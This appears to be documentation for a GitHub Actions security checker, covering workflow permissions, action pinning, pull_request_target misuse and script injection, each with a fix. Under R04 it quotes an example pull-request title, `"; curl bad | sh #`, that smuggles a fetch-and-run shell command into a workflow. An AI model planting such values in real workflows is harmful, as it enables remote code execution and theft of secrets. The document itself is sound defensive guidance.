# Rules R01 to R04 (GitHub Actions)

## R01 permissions

Without a `permissions:` block the token gets the repository default, often read and write. `permissions: write-all` is the same on purpose.

Fix: add at the top level

    permissions:
      contents: read

then grant `pull-requests: write` or similar per job only when a step needs it.

## R02 action pinning

`uses: owner/action@v4` follows a tag. Tags and branches can be moved by whoever controls the action repository. A full 40 character commit SHA cannot.

Fix: `uses: owner/action@<40 hex> # v4`. Local actions (`./path`) and `docker://` references are not reported.

## R03 pull_request_target with PR checkout (critical)

`pull_request_target` runs in the context of the base repository with its secrets and a write token. Checking out `github.event.pull_request.head.*` or `github.head_ref` runs the contributor's code with those powers.

Fix: use `pull_request` for builds and tests. If you need the privileged trigger, never check out or run PR code in that workflow. Split into an unprivileged build and a privileged step that only reads its artifact as data.

## R04 untrusted input in run

`${{ github.event.* }}` is expanded before the shell sees it. A title like `"; curl bad | sh #` becomes part of the script.

Fix: map the value to an environment variable and quote it.

    env:
      TITLE: ${{ github.event.pull_request.title }}
    run: echo "$TITLE"
